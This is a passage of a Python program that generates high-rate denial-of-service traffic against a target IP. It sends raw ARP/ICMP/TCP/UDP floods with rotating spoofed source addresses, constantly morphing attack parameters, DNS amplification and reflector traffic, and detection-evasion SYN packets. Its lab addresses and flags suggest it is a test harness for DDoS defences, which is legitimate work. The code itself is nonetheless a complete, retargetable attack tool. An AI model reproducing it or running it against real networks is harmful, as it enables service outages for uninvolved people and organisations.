        rng, src_mac_b, dst_mac_b, cur_profile,
        pool_size=args.pool_size, batch=args.batch,
        dst_ip=dst_ip, include_dns_direct=use_dns_direct,
        ip_mode=ip_mode,
    )

    morph_mode = args.morph_mode
    if morph_mode == "auto":
        morph_mode = "packets" if args.pps > 0 else "wall"

    state_lock = threading.Lock()
    state_ref = {"snapshot": (cur_profile, active_bank)}
    stop_ev = threading.Event()
    used_attacker_ips = set(cur_profile["active_ips"])
    epoch_history = [_epoch_summary_record(cur_profile, active_bank, "init", 0.0)]
    print(json.dumps({"seed": run_seed, **epoch_history[0]}), flush=True)

    dns_stats = {"dns_queries_tx": 0, "dns_send_errors": 0, "dns_query_bytes": 0, "reflectors_found": len(reflectors)}
    dns_thread = None
    if reflectors and not args.no_dns and not args.dns_direct:
        token = hashlib.sha256(f"multi-{run_seed}".encode()).hexdigest()[:16]
        dns_thread = threading.Thread(
            target=_dns_worker,
            args=(stop_ev, state_lock, state_ref, reflectors, run_seed, token, dns_stats, dst_ip),
            daemon=True,
        )
        dns_thread.start()

    transition_q = queue.Queue(maxsize=2) if morph_mode == "packets" else None

    def _morph_worker():
        if morph_mode == "packets":
            epoch_idx = 0
            prof = cur_profile
            next_morph_pkt = max(1, int(round(prof["duration_s"] * args.pps)))
            next_rot_pkt = max(1, int(round(prof["ip_rotate_s"] * args.pps)))
            total_budget = int(round(args.seconds * args.pps)) + args.batch * 2
            while not stop_ev.is_set():
                threshold = min(next_morph_pkt, next_rot_pkt)
                if threshold > total_budget:
                    break
                if threshold == next_morph_pkt:
                    epoch_idx += 1
                    prof = sample_morph_profile(
                        morph_rng, ip_pool,
                        morph_min_s=args.morph_min_s, morph_max_s=args.morph_max_s,
                        ip_rot_min_s=args.ip_rot_min_s, ip_rot_max_s=args.ip_rot_max_s,
                        epoch_idx=epoch_idx, include_dns_direct=use_dns_direct,
                        include_evasion=args.include_evasion,
                    )
                    new_bank = build_raw_bank(
                        morph_rng, src_mac_b, dst_mac_b, prof,
                        pool_size=args.pool_size, batch=args.batch,
                        dst_ip=dst_ip, include_dns_direct=use_dns_direct,
                        ip_mode=ip_mode,
                    )
                    next_morph_pkt = threshold + max(1, int(round(prof["duration_s"] * args.pps)))
                    next_rot_pkt = threshold + max(1, int(round(prof["ip_rotate_s"] * args.pps)))
                    ev_name = "morph"
                else:
                    prof = rotate_profile_ips(
                        morph_rng, prof, ip_pool,
                        ip_rot_min_s=args.ip_rot_min_s, ip_rot_max_s=args.ip_rot_max_s,
                    )
                    new_bank = build_raw_bank(
                        morph_rng, src_mac_b, dst_mac_b, prof,
                        pool_size=args.pool_size, batch=args.batch,
                        dst_ip=dst_ip, include_dns_direct=use_dns_direct,
                        ip_mode=ip_mode,
                    )
                    next_rot_pkt = threshold + max(1, int(round(prof["ip_rotate_s"] * args.pps)))
                    ev_name = "ip_rotate"
                item = (threshold, ev_name, prof, new_bank)
                while not stop_ev.is_set():
                    try:
                        transition_q.put(item, timeout=0.05)
                        break
                    except queue.Full:
                        continue
            return

        t0 = time.monotonic()
        epoch_idx = 0
        prof = cur_profile
        next_morph = t0 + prof["duration_s"]
        next_ip_rot = t0 + prof["ip_rotate_s"]
        while not stop_ev.is_set():
            now = time.monotonic()
            nxt = min(next_morph, next_ip_rot)
            if nxt > now:
                stop_ev.wait(min(0.05, nxt - now))
                continue
            elapsed = round(now - t0, 3)
            if now >= next_morph:
                epoch_idx += 1
                prof = sample_morph_profile(
                    morph_rng, ip_pool,
                    morph_min_s=args.morph_min_s, morph_max_s=args.morph_max_s,
                    ip_rot_min_s=args.ip_rot_min_s, ip_rot_max_s=args.ip_rot_max_s,
                    epoch_idx=epoch_idx, include_dns_direct=use_dns_direct,
                    include_evasion=args.include_evasion,
                )
                new_bank = build_raw_bank(
                    morph_rng, src_mac_b, dst_mac_b, prof,
                    pool_size=args.pool_size, batch=args.batch,
                    dst_ip=dst_ip, include_dns_direct=use_dns_direct,
                    ip_mode=ip_mode,
                )
                next_morph = now + prof["duration_s"]
                next_ip_rot = now + prof["ip_rotate_s"]
                ev_name = "morph"
            else:
                prof = rotate_profile_ips(
                    morph_rng, prof, ip_pool,
                    ip_rot_min_s=args.ip_rot_min_s, ip_rot_max_s=args.ip_rot_max_s,
                )
                new_bank = build_raw_bank(
                    morph_rng, src_mac_b, dst_mac_b, prof,
                    pool_size=args.pool_size, batch=args.batch,
                    dst_ip=dst_ip, include_dns_direct=use_dns_direct,
                    ip_mode=ip_mode,
                )
                next_ip_rot = now + prof["ip_rotate_s"]
                ev_name = "ip_rotate"
            # Atomic reference swap keeps TX hot path lock-free.
            state_ref["snapshot"] = (prof, new_bank)
            rec = _epoch_summary_record(prof, new_bank, ev_name, elapsed)
            with state_lock:
                used_attacker_ips.update(prof["active_ips"])
                epoch_history.append(rec)
            print(json.dumps(rec), flush=True)

    morph_thread = threading.Thread(target=_morph_worker, daemon=True)
    morph_thread.start()

    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((args.iface, 0))
    node1_gen.enable_qdisc_bypass(sock)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 16 << 20)
    fd = sock.fileno()

    sent_raw = 0
    sent_l2_bytes = 0
    errors_raw = 0
    raw_class_approx = {c: 0.0 for c in ALL_FIVE_CLASSES}
    raw_class_exact = {c: {"packets": 0, "l2_bytes": 0} for c in ALL_FIVE_CLASSES}
    raw_evasion_approx = 0.0
    host_before = node1_gen.read_host_metrics()
    t_start = time.monotonic_ns()
    t_end = t_start + int(args.seconds * 1_000_000_000)
    next_due = float(t_start)
    next_trans = None

    try:
        while True:
            now = time.monotonic_ns()
            if now >= t_end:
                break
            if transition_q is not None:
                if next_trans is None:
                    try:
                        next_trans = transition_q.get_nowait()
                    except queue.Empty:
                        next_trans = None
                while next_trans is not None and sent_raw >= next_trans[0]:
                    _, ev_name, new_prof, new_bank = next_trans
                    state_ref["snapshot"] = (new_prof, new_bank)
                    rec = _epoch_summary_record(new_prof, new_bank, ev_name, round((now - t_start) / 1e9, 3))
                    with state_lock:
                        used_attacker_ips.update(new_prof["active_ips"])
                        epoch_history.append(rec)
                    print(json.dumps(rec), flush=True)
                    try:
                        next_trans = transition_q.get_nowait()
                    except queue.Empty:
                        next_trans = None

            prof, bank = state_ref["snapshot"]
            bmax = min(bank["batch"], prof["batch_max"])
            bmin = min(bmax, prof["batch_min"])
            send_cnt = bmax if args.fixed_batch else tx_rng.randint(bmin, bmax)
            if args.pps > 0:
                rem = next_due - now
                if rem > 250_000:
                    time.sleep((rem - 150_000) / 1e9)
                while time.monotonic_ns() < next_due:
                    pass

            # Random batch selection breaks sequential ring repetition inside each active bank
            bidx = tx_rng.randrange(bank["n_batches"])
            b = bank["batches"][bidx]
            ctypes.set_errno(0)
            rc = _LIBC.sendmmsg(fd, b, send_cnt, 0)
            if args.pps > 0:
                actual_cnt = rc if rc > 0 else 1
                if args.no_jitter:
                    jit_mult = 1.0
                else:
                    jitter = prof["jitter_ratio"]
                    lo_m = max(0.05, 1.0 - jitter)
                    hi_m = 2.0 - lo_m
                    jit_mult = tx_rng.uniform(lo_m, hi_m)
                interval_ns = (actual_cnt * 1_000_000_000.0 / args.pps) * jit_mult
                # Preserve bounded pacing credit (up to 50 ms) to avoid systematic rate under-delivery.
                floor_due = float(time.monotonic_ns()) - 50_000_000.0
                next_due = max(floor_due, next_due + interval_ns)
            if rc > 0:
                sent_raw += rc
                base = bidx * bank["batch"]
                classes_arr = bank["frame_classes"]
                lens_arr = bank["frame_lens"]
                for k in range(rc):
                    c_sent = classes_arr[base + k]
                    flen = lens_arr[base + k]
                    raw_class_exact[c_sent]["packets"] += 1
                    raw_class_exact[c_sent]["l2_bytes"] += flen
                    sent_l2_bytes += flen
                for cname, w in prof["class_weights"].items():
                    raw_class_approx[cname] = raw_class_approx.get(cname, 0.0) + rc * w
                raw_evasion_approx += rc * bank["evasion_syn_frac"]
            else:
                errors_raw += 1
                err = ctypes.get_errno()
                if err in (errno.ENOBUFS, errno.EAGAIN, errno.EWOULDBLOCK):
                    time.sleep(0.0002)
    finally:
        stop_ev.set()
        elapsed_s = max(1e-9, (time.monotonic_ns() - t_start) / 1e9)
        sock.close()
        morph_thread.join(timeout=2.0)
        if dns_thread is not None:
            dns_thread.join(timeout=2.0)

    host_after = node1_gen.read_host_metrics()
    with state_lock:
        hist_snap = list(epoch_history)
        actual_attacker_ips = sorted(used_attacker_ips)
    report = {
        "mode": "multi_attack_adaptive_random",
        "ip_mode": ip_mode,
        "unique_pool_ips": len(ip_pool),
        "unique_pool_slash24s": pool_slash24s,
        "attacker_ips": actual_attacker_ips,
        "seed": run_seed,
        "morph_mode": morph_mode,
        "iface": args.iface,
        "dst_mac": args.dst_mac,
        "dst_ip": dst_ip,
        "dns_direct": use_dns_direct,
        "include_evasion": bool(args.include_evasion),
        "target_pps": args.pps,
        "duration_s": round(elapsed_s, 4),
        "raw_tx_packets": sent_raw,
        "raw_l2_bytes_total": sent_l2_bytes,
        "raw_send_errors": errors_raw,
        "raw_achieved_pps": round(sent_raw / elapsed_s, 1),
        "raw_class_counts_approx": {k: int(round(v)) for k, v in raw_class_approx.items() if v > 0},
        "raw_class_exact": raw_class_exact,
        "raw_evasion_syn_approx": int(round(raw_evasion_approx)),
        "dns": dns_stats,
        "morph_epochs": sum(1 for e in hist_snap if e["event"] in ("init", "morph")),
        "ip_rotations": sum(1 for e in hist_snap if e["event"] == "ip_rotate"),
        "history": hist_snap,
        "host_before": host_before,
        "host_after": host_after,
    }
    if args.out:
        save(args.out, report)
    tgt_pps = float(report["target_pps"] or 0)
    ach_pps = float(report["raw_achieved_pps"] or 0.0)
    print(json.dumps({
        "seed": run_seed,
        "ip_mode": ip_mode,
        "unique_pool_ips": len(ip_pool),
        "attacker_ips": actual_attacker_ips,
        "duration_s": report["duration_s"],
        "target_pps": report["target_pps"],
        "raw_tx_packets": sent_raw,
        "arp_tx_packets": int((raw_class_exact.get("arp") or {}).get("packets", 0)),
        "raw_achieved_pps": report["raw_achieved_pps"],
        "offered_pps_drift_pct": round(100.0 * (ach_pps - tgt_pps) / tgt_pps, 3) if tgt_pps > 0 else 0.0,
        "raw_evasion_syn_approx": report["raw_evasion_syn_approx"],
        "raw_send_errors": errors_raw,
        "dns_queries_tx": dns_stats.get("dns_queries_tx", 0),
        "morph_epochs": report["morph_epochs"],
        "ip_rotations": report["ip_rotations"],
    }))
    return 0


def build_parser():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--iface", default=env.get_env("LAPIS_NODE1_IFACE", ""))
    p.add_argument("--dst-mac", default=env.get_env("LAPIS_NODE2_OUTSIDE_MAC", "bc:24:11:62:80:25"))
    p.add_argument("--dst-ip", default=frames.VICTIM_IP, help="Target victim IP (default 198.18.20.10)")
    p.add_argument("--src-mac", default=None)
    p.add_argument("--seconds", type=float, default=600.0, help="Total test duration in seconds (default: 600 = 10 min)")
    p.add_argument("--pps", type=int, default=0, help="Target raw-TX PPS across ARP/ICMP/TCP/UDP (0 = wire max)")
    p.add_argument("--seed", type=int, default=None, help="Required fixed RNG seed for reproducible runs")
    p.add_argument("--morph-min-s", type=float, default=5.0, help="Min seconds before full parameter re-randomization")
    p.add_argument("--morph-max-s", type=float, default=10.0, help="Max seconds before full parameter re-randomization")
    p.add_argument("--ip-rot-min-s", type=float, default=0.3, help="Min seconds between random source-IP rotations")
    p.add_argument("--ip-rot-max-s", type=float, default=1.8, help="Max seconds between random source-IP rotations")
    p.add_argument("--pool-size", type=int, default=4096, help="Prebuilt frame bank size (multiple of --batch)")
    p.add_argument("--batch", type=int, default=64, help="Max sendmmsg batch size (1..64)")
    p.add_argument("--fixed-batch", action="store_true", help="Keep constant batch size in paced and wire-max modes")
    p.add_argument("--morph-mode", choices=("auto", "packets", "wall"), default="auto",
                   help="Trigger morph/IP-rotation by deterministic packet budget (auto when --pps > 0) or wall clock")
    p.add_argument("--no-jitter", action="store_true", help="Disable inter-batch timing jitter in paced mode")
    p.add_argument("--ip-mode", choices=("shared24", "disjoint"), default="shared24",
                   help="Source IP topology: shared24 (CGNAT 100.64.24.100..254) or disjoint (RFC 6890/2544 botnet 198.19.1..254.x)")
    p.add_argument("--disjoint-ips", type=int, default=DISJOINT_DEFAULT_POOL_SIZE,
                   help="Unique spoofed source IPs in disjoint mode (spread across 254 /24 prefixes, default 4096)")
    p.add_argument("--ip-pool", default=None, help="Optional comma-separated subset of allowed lab IPs")
    p.add_argument("--no-dns", action="store_true", help="Disable concurrent ddr*h DNS reflector queries")
    p.add_argument("--dns-direct", action="store_true", help="Send direct randomized DNS amplification responses (QR=1, sport=53) inside raw bank")
    p.add_argument("--include-evasion", action="store_true", help="Include RFC 9293 SYN+payload & IPv4 NOP-option evasion SYNs in TCP attack bank")
    p.add_argument("--require-dns", action="store_true", help="Fail if ddr0h..ddr3h reflector interfaces are not up")
    p.add_argument("--isolated-confirmed", action="store_true")
    p.add_argument("--out", default=None, help="Optional output JSON report path")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)
    if args.morph_min_s <= 0 or args.morph_max_s < args.morph_min_s:
        raise SystemExit("--morph-min-s / --morph-max-s invalid")
    if args.ip_rot_min_s <= 0 or args.ip_rot_max_s < args.ip_rot_min_s:
        raise SystemExit("--ip-rot-min-s / --ip-rot-max-s invalid")
    if not 1 <= args.batch <= 64:
        raise SystemExit("--batch must be 1..64")
    return run_multi_attack(args)


if __name__ == "__main__":
    sys.exit(main())
